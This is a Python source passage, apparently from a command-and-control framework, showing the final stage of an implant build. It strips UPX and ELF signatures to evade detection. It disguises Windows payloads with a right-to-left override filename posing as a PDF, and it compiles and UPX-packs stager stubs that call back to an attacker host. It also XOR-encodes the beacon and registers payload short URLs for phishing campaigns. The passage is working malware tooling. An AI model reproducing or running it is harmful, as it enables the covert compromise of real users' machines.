        # --- Anti-UPX / Anti-ELF patching (Linux only in original) ---
        if platform == "linux":
            for target in (line, "monrev"):
                cmd_anti_upx = (
                    "cd sessions ; perl -i -0777 -pe 's/^(.{64})(.{0,256})UPX!.{4}/$1$2\\0\\0\\0\\0\\0\\0\\0\\0/s' \""
                    + target
                    + '"'
                )
                cmd_ant_elf = (
                    "cd sessions ; perl -i -0777 -pe 's/^(.{64})(.{0,256})\\x7fELF/$1$2\\0\\0\\0\\0/s' \""
                    + target
                    + '"'
                )
                self.cmd(cmd_anti_upx)
                self.cmd(cmd_ant_elf)

        elif platform == "windows":
            newname = (
                self.sessions_dir + "/" + binary.split(".")[0] + "\u202e" + ".pdfx"[::-1] + binary.split(".")[1]
            ).encode("utf-8")
            print_msg("New Camuflage File " + str(newname))
            shutil.copy(file, newname)

        # --- Stub build (stage integrity pinned to the final binary bytes) ---
        from modules.stub_template_sync import synchronize

        synchronize()
        stage_path = Path(self.sessions_dir) / binary
        try:
            stage_digest = hashlib.sha256(stage_path.read_bytes()).hexdigest()
        except OSError:
            stage_digest = ""
        if platform == "linux":
            with open("sessions/implant/stub_lin.c", "r") as f:
                stub = f.read()
            stub = _render_template(stub, {"lhost": stage_host, "lport": lport, "stage_sha256": stage_digest})
            _write("sessions/stub.c", stub)
            self.cmd("gcc -o sessions/stub sessions/stub.c -lcurl -lcrypto && upx sessions/stub")
        elif platform == "windows":
            with open("sessions/implant/stub.c", "r") as f:
                stub = f.read()
            stub = _render_template(stub, {"lhost": stage_host, "lport": stage_port, "stage_sha256": stage_digest})
            _write("sessions/stub.c", stub)
            lab_flags = _lab_compile_flags()
            self.cmd(
                "x86_64-w64-mingw32-gcc -o sessions/stub.exe sessions/stub.c -lwinhttp -ladvapi32 -s -Os -static -fno-stack-protector -lcrypt32 "
                + lab_flags
                + " && upx sessions/stub.exe"
            )

        # --- Beacon encryption ---
        self.toastr(f"Encrypting beacon {binary}...", type="info")
        src_path = Path(self.sessions_dir) / binary
        enc_path = Path(self.sessions_dir) / f"beacon_{platform}.enc"
        try:
            data = src_path.read_bytes()
            xor_data = bytes([b ^ 0x33 for b in data])
            b64_data = base64.b64encode(xor_data)
            enc_path.write_bytes(b64_data)
        except OSError as exc:
            print_msg(f"Beacon encryption failed: {exc}")
        print_msg(f"Go agent {implantgo} compiled successfully.")

        # --- MD5 ---
        self.cmd(f"md5sum {self.sessions_dir}/{binary}")

        # --- Metadata JSON ---
        now_str = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        json_content = {
            "id": random_string,
            "name": line,
            "binary": f"{path}/sessions/{binary}",
            "url_binary": f"{protocol}://{lhost}:{lport}/s/{binary}",
            "os_id": choice,
            "os": platform,
            "rhost": self.params["rhost"],
            "log": f"{line}.log",
            "user_agent": user_agent,
            "malleable_route": malleable,
            "url": f"{protocol}://{lhost}:{lport}",
            "sleep": sleep,
            "username": self.c2_user,
            "password": self.c2_pass,
            "working_path": working_dir,
            "payload": payload,
            "created": now_str,
        }
        with open(implant_config_json, "w+") as f:
            json.dump(json_content, f, indent=4)

        # --- Short URLs ---
        json_file = self.sessions_dir + "/phishing/campaigns/short_urls.json"
        if not os.path.exists(json_file):
            short_urls = {}
        else:
            with open(json_file, "r") as f:
                short_urls = json.load(f)

        _payloads_to_register = {
            line: f"/s/{binary}",
            "stub": "/s/stub",
            "beacon_windows.enc": "/s/beacon_windows.enc",
            "beacon_linux.enc": "/s/beacon_linux.enc",
            "r": "/s/r",
        }
        for short_name, target_path in _payloads_to_register.items():
            if short_name in short_urls:
                print_warn(f"Entry '{short_name}' already exists in short urls")
            short_urls[short_name] = {
                "original_url": f"{protocol}://{lhost}{target_path}",
                "active": True,
                "created_at": datetime.now().isoformat(),
            }
        with open(json_file, "w") as f:
            json.dump(short_urls, f, indent=2)
        print_msg("Created entries in shorts urls")

        # --- C2 server ---
        self.onecmd("create_session_json")
        server_cmd = f"python3 -W ignore lazyc2.py {lport} {self.c2_user} {self.c2_pass}"

        elapsed = time.monotonic() - start_time
        print_msg(f"Build completed in {elapsed:.1f}s")
        REGISTRY.inc(
            "c2_builds_total",
            labels={"platform": platform, "status": "success"},
        )

        result = {
            "c2_url": f"{protocol}://{lhost}:{lport}",
            "c2_clientid": line.strip(),
            "c2_auth": (self.c2_user, self.c2_pass),
            "lhost": lhost,
            "lport": lport,
            "platform": platform,
            "binary": binary,
            "server_cmd": server_cmd,
            "port_in_use": is_port_in_use(int(lport)),
        }
        return result
